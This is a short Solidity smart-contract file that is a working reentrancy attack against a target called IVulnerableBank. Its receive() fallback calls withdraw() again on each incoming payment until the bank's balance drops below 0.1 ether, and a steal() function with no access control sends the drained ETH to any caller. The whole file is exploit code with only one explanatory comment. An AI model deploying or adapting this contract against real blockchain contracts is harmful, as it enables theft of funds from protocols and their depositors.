// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IVulnerableBank {
    function deposit() external payable;
    function withdraw() external;
}

contract Attack {
    IVulnerableBank public vulnerableBank;
    
    constructor(address _vulnerableBank) {
        vulnerableBank = IVulnerableBank(_vulnerableBank);
    }
    
    function attack() external payable {
        vulnerableBank.deposit{value: msg.value}();
        vulnerableBank.withdraw();
    }
    
    // ⚡ RE-ENTRANCY: Called when receiving ETH
    receive() external payable {
        if (address(vulnerableBank).balance >= 0.1 ether) {
            vulnerableBank.withdraw();
        }
    }
    
    function steal() public {
        payable(msg.sender).transfer(address(this).balance);
    }
}